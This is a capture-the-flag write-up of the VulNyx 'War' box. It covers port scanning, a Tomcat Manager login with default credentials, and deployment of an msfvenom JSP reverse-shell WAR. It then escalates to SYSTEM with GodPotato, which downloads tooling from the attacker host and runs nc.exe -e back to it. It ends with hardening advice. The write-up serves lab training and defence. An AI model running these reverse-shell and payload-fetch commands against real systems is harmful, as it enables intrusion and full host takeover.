# VulNyx Write-Up: War

| Field      | Details                              |
|------------|--------------------------------------|
| Platform   | [VulNyx](https://vulnyx.com/)        |
| Machine    | War                                  |
| OS         | Windows 10 (22H2, build 19045)       |
| Target IP  | `10.0.0.93` (NetBIOS `WAR`)          |
| Author     | Samurai                              |
| Date       | December 24, 2026                    |

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Enumeration — Apache Tomcat Manager](#2-web-enumeration--apache-tomcat-manager)
3. [Initial Access — Malicious WAR Deployment](#3-initial-access--malicious-war-deployment)
4. [Privilege Escalation — `SeImpersonate` → GodPotato](#4-privilege-escalation--seimpersonate--godpotato)
5. [Summary](#5-summary)

---

## 1. Reconnaissance

Initial port discovery was performed with **RustScan**, which hands off to **Nmap** for service and version detection:

```bash
rustscan -a 10.0.0.93 --ulimit 5000
```

```text
Open 10.0.0.93:135
Open 10.0.0.93:139
Open 10.0.0.93:445
Open 10.0.0.93:8080
Open 10.0.0.93:49664-49670   (RPC dynamic range)
```

A focused version scan against the interesting ports confirmed the stack:

```bash
nmap -A -Pn -T4 -p135,139,445,8080 10.0.0.93 -oN nmap.out
```

```text
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
8080/tcp open  http          Apache Tomcat (language: en)
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/11.0.1
Running: Microsoft Windows 10
OS details: Microsoft Windows 10 1709 - 22H2
Host script results:
|_nbstat: NetBIOS name: WAR
|_  smb2-security-mode: 3.1.1: Message signing enabled but not required
```

**Open Ports:**

| Port        | Service | Version / Notes                      |
|-------------|---------|--------------------------------------|
| 135         | MSRPC   | Microsoft Windows RPC                 |
| 139 / 445   | SMB     | `netbios-ssn` / `microsoft-ds`        |
| 8080        | HTTP    | **Apache Tomcat 11.0.1**              |
| 49664–49670 | MSRPC   | Dynamic RPC endpoints                 |

A **Windows 10** host named **WAR** running **Apache Tomcat 11.0.1** on port 8080. SMB (445) exposed no useful anonymous access, so the Tomcat instance is the obvious attack surface.

---

## 2. Web Enumeration — Apache Tomcat Manager

Tomcat 11.0.1 is in range of **CVE-2025-24813** (partial-PUT deserialization RCE), so that was tried first. Both public PoCs failed — the server rejects the write with `405`, meaning the vulnerable default servlet write path (`readonly=false`) is **not** enabled:

```bash
python3 CVE-2025-24813-PoC.py -t 10.0.0.93 -p 8080 --protocol http
python3 CVE-2025-24813.py --command whoami http://10.0.0.93:8080
```

```text
[-] Exploit failed: PUT rejected (status: 405).
[-] Not writable (HTTP 405)
```

With the CVE path closed, the **Tomcat Manager** application was tested for weak credentials. The default pair **`admin:tomcat`** authenticated successfully:

```bash
curl -L http://10.0.0.93:8080/manager/html -u 'admin:tomcat'
```

```text
Tomcat Web Application Manager
Message: OK
...
Tomcat Version: Apache Tomcat/11.0.1   OS Name: Windows 10   Hostname: WAR   IP: 10.0.0.93
```

Manager access on Tomcat is effectively remote code execution — the **Deploy** form accepts an arbitrary **WAR** archive, which Tomcat will unpack and run.

---

## 3. Initial Access — Malicious WAR Deployment

A JSP reverse-shell payload was generated with **msfvenom** and packaged as a WAR (renamed to a benign-looking context):

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.165 LPORT=1337 -f war -o rev.war
mv rev.war senaniska.war
```

The WAR was uploaded through the authenticated Manager **Deploy** form; browsing its context path triggered the JSP, returning a shell to a waiting listener:

```bash
rlwrap nc -nvlp 1337
```

```text
connect to [10.0.0.165] from (UNKNOWN) [10.0.0.93] 64355
Microsoft Windows [Version 10.0.19045.2965]

C:\Program Files\Apache Software Foundation\Tomcat 11.0>
```

The foothold runs as the **Tomcat service account** (`NT AUTHORITY\NETWORK SERVICE`). Checking token privileges revealed the key finding — **`SeImpersonatePrivilege` is enabled**:

```powershell
whoami /priv
```

```text
Privilege Name                Description                               State
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

`SeImpersonatePrivilege` on a service account is the canonical Windows local-privesc primitive — it enables a "Potato"-family attack to impersonate `SYSTEM`.

> **Note:** No `user.txt` was captured during this run — the Tomcat service foothold was taken straight to `SYSTEM`. If the box stages a user flag, add it here.

---

## 4. Privilege Escalation — `SeImpersonate` → GodPotato

Because the account holds **`SeImpersonatePrivilege`**, [**GodPotato**](https://github.com/BeichenDream/GodPotato) was used to abuse the RPC/DCOM authentication-relay trick and spawn a process as `SYSTEM`. The `.NET` runtime version was confirmed first (GodPotato-NET4 targets `.NET 4`), then the exploit and `nc.exe` were pulled from a Python web server on the attacker host:

```powershell
# attacker: python3 -m http.server 80
curl 10.0.0.165/GodPotato-NET4.exe -o GodPotato-NET4.exe
.\GodPotato-NET4.exe -cmd "C:\Windows\System32\cmd.exe /c C:\temp\nc.exe -e powershell 10.0.0.165 1338"
```

```text
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] Start Search System Token
[*] PID : 808 Token:0x788  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 2108
```

GodPotato located a `SYSTEM` token and launched the `nc.exe` payload under it, returning a **SYSTEM** shell on the second listener:

```bash
rlwrap nc -nvlp 1338
```

```powershell
PS C:\TEMP> whoami
nt authority\system
PS C:\TEMP> cat C:\users\administrator\desktop\root.txt
1399d5ba705df14146335def4ff64520
```

**Root flag:** `1399d5ba705df14146335def4ff64520`

---

## 5. Summary

| Phase                | Technique                                                                | Result                                          |
|----------------------|--------------------------------------------------------------------------|-------------------------------------------------|
| Recon                | RustScan & Nmap                                                          | Windows 10 `WAR`; Apache Tomcat 11.0.1 on 8080  |
| Web Enumeration      | CVE-2025-24813 (failed, `405`) → Tomcat Manager default creds           | `admin:tomcat` → Manager access                 |
| Initial Access       | `msfvenom` JSP WAR deployed via Manager → reverse shell                  | `NT AUTHORITY\NETWORK SERVICE` shell            |
| Privilege Escalation | `SeImpersonatePrivilege` abused with **GodPotato**                       | `NT AUTHORITY\SYSTEM`; root flag                |

### Key Takeaways

- **Never expose the Tomcat Manager with default credentials.** `admin:tomcat` turned a web port into remote code execution. Remove/rename the Manager app on production, bind it to localhost, and set strong, unique `tomcat-users.xml` passwords.
- **WAR deployment is code execution by design.** Anyone who can reach the Manager Deploy form can run arbitrary code. Restrict the `manager-gui`/`manager-script` roles to trusted administrators and segment the management interface.
- **Patch the stack, but don't rely on one control.** The Tomcat 11.0.1 CVE-2025-24813 path was closed (`readonly` default), yet weak credentials gave the same outcome. Defense in depth matters — one hardened setting does not secure the service.
- **Service accounts with `SeImpersonatePrivilege` are one step from SYSTEM.** A `NETWORK SERVICE` foothold plus GodPotato/PrintSpoofer yields full compromise. Run services with least privilege and keep the host patched so impersonation-relay techniques are mitigated.
- **Watch outbound and staging directories.** Tooling was pulled to `C:\TEMP` over HTTP and reverse shells dialed out freely. Egress filtering and application allow-listing would have broken both the download and the callback.
